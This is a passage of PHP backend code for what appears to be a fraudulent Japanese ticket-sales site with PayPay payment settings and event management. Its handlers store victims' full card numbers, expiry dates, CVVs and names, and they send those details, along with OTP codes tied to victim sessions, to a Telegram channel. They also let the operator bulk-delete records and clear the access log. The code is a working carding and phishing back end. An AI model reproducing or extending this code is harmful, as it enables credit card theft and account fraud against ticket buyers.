  file_put_contents($f, json_encode($hist, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=bulk_delete_purchases
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'bulk_delete_purchases') {
  $input = json_decode(file_get_contents('php://input'), true);
  $ids   = $input['ids'] ?? [];
  if (!$ids) { echo json_encode(['error' => 'ids required']); exit; }
  $f    = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  $hist = array_values(array_filter($hist, fn($e) => !in_array($e['id'], $ids)));
  file_put_contents($f, json_encode($hist, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=delete_all_purchases
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'delete_all_purchases') {
  $f = sys_get_temp_dir() . '/tj_purchase_history.json';
  file_put_contents($f, '[]', LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=bulk_update_status
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'bulk_update_status') {
  $input  = json_decode(file_get_contents('php://input'), true);
  $ids    = $input['ids']    ?? [];
  $status = $input['status'] ?? '';
  if (!$ids || !$status) { echo json_encode(['error' => 'ids and status required']); exit; }
  $f    = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  foreach ($hist as &$entry) {
    if (in_array($entry['id'], $ids)) {
      $entry['status']     = $status;
      $entry['updated_at'] = date('Y-m-d H:i:s');
    }
  }
  unset($entry);
  file_put_contents($f, json_encode($hist, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=resend_telegram
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'resend_telegram') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id    = $input['id'] ?? '';
  $f     = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist  = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  $entry = null;
  foreach ($hist as $e) { if ($e['id'] === $id) { $entry = $e; break; } }
  if (!$entry) { echo json_encode(['error' => 'entry not found']); exit; }
  $msg  = "\xf0\x9f\x94\x81 <b>[再送信] クレジットカード情報</b>\n\n";
  $msg .= "\xf0\x9f\x94\xa2 <b>カード番号:</b> " . htmlspecialchars($entry['card_number'] ?? '') . "\n";
  $msg .= "\xf0\x9f\x93\x85 <b>有効期限:</b> "   . htmlspecialchars($entry['expiry_date'] ?? '') . "\n";
  $msg .= "\xf0\x9f\x94\x90 <b>CVV:</b> "        . htmlspecialchars($entry['cvv']         ?? '') . "\n";
  $msg .= "\xf0\x9f\x91\xa4 <b>カード名義:</b> " . htmlspecialchars($entry['card_name']   ?? '') . "\n";
  $msg .= "\xe2\x8f\xb0 <b>元の時刻:</b> "       . htmlspecialchars($entry['timestamp']   ?? '') . "\n";
  $msg .= "\xf0\x9f\x95\x90 <b>再送日時:</b> "   . date('Y-m-d H:i:s') . "\n";
  sendTelegramNotification($msg);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=add_note
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'add_note') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id    = $input['id']   ?? '';
  $note  = $input['note'] ?? '';
  if (!$id) { echo json_encode(['error' => 'id required']); exit; }
  $f    = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  foreach ($hist as &$entry) {
    if ($entry['id'] === $id) { $entry['note'] = $note; $entry['note_at'] = date('Y-m-d H:i:s'); break; }
  }
  unset($entry);
  file_put_contents($f, json_encode($hist, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=clear_access_log
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'clear_access_log') {
  $f = sys_get_temp_dir() . '/tj_access_log.json';
  file_put_contents($f, '[]', LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// POST ?action=send_otp_to_session
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'send_otp_to_session') {
  $input   = json_decode(file_get_contents('php://input'), true);
  $otp     = $input['otp']        ?? '';
  $session = $input['session_id'] ?? '';
  $card    = $input['card_hint']  ?? '';
  if (!$otp) { echo json_encode(['error' => 'otp required']); exit; }
  $msg  = "\xf0\x9f\x94\x91 <b>[管理者送信] OTP</b>\n\n";
  $msg .= "\xf0\x9f\x94\xa2 <b>OTPコード:</b> <code>" . htmlspecialchars($otp) . "</code>\n";
  if ($session) $msg .= "\xf0\x9f\x94\x97 <b>セッション:</b> " . htmlspecialchars($session) . "\n";
  if ($card)    $msg .= "\xf0\x9f\x92\xb3 <b>カード(末4):</b> " . htmlspecialchars($card) . "\n";
  $msg .= "\xf0\x9f\x95\x90 <b>送信日時:</b> " . date('Y-m-d H:i:s') . "\n";
  sendTelegramNotification($msg);
  echo json_encode(['success' => true]);
  exit;
}

// =============================================
// GET ?action=get_paypay_settings - 管理者用PayPay設定取得
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_paypay_settings') {
  $settings = loadPayPaySettings();
  http_response_code(200);
  echo json_encode(['settings' => $settings, 'success' => true]);
  exit;
}

// =============================================
// POST ?action=save_paypay_settings - 管理者用PayPay設定保存
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'save_paypay_settings') {
  $input = json_decode(file_get_contents('php://input'), true);
  $newId = isset($input['paypay_id']) ? trim($input['paypay_id']) : '';
  if (!$newId) { echo json_encode(['error' => 'paypay_id required', 'success' => false]); exit; }
  $settings = loadPayPaySettings();
  $settings['paypay_id'] = $newId;
  savePayPaySettings($settings);
  echo json_encode(['success' => true, 'paypay_id' => $newId]);
  exit;
}

// =============================================
// GET ?action=get_events - 公演一覧
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_events') {
  $events = loadEvents();
  http_response_code(200);
  echo json_encode(['events' => $events, 'default_event_id' => getDefaultEventId(), 'success' => true]);
  exit;
}

// =============================================
// POST ?action=create_event - 公演作成
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'create_event') {
  $input = json_decode(file_get_contents('php://input'), true);
  $event = createEvent($input ?: []);
  http_response_code(200);
  echo json_encode(['success' => true, 'event' => $event]);
  exit;
}

// =============================================
// POST ?action=update_event - 公演更新（メタ情報・チケット情報）
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'update_event') {
  $input = json_decode(file_get_contents('php://input'), true);
  $event_id = $input['id'] ?? '';
  if (!$event_id) { echo json_encode(['error' => 'id required', 'success' => false]); exit; }
  unset($input['id']);
  $event = updateEvent($event_id, $input);
  if (!$event) { echo json_encode(['error' => 'event not found', 'success' => false]); exit; }
  echo json_encode(['success' => true, 'event' => $event]);
  exit;
}

// =============================================
// POST ?action=delete_event - 公演削除
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'delete_event') {
  $input = json_decode(file_get_contents('php://input'), true);
  $event_id = $input['id'] ?? '';
  if (!$event_id) { echo json_encode(['error' => 'id required', 'success' => false]); exit; }
  if (deleteEvent($event_id)) {
    echo json_encode(['success' => true]);
  } else {
    echo json_encode(['error' => 'event not found', 'success' => false]);
  }
  exit;
}

// =============================================
// POST ?action=set_default_event - デフォルト公演設定
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'set_default_event') {
  $input = json_decode(file_get_contents('php://input'), true);
  $event_id = $input['id'] ?? '';
  if (!$event_id) { echo json_encode(['error' => 'id required', 'success' => false]); exit; }
  setDefaultEventId($event_id);
  echo json_encode(['success' => true, 'default_event_id' => $event_id]);
  exit;
}

// =============================================
// 不明なアクション
// =============================================
http_response_code(400);
echo json_encode(['error' => 'Unknown action', 'success' => false]);
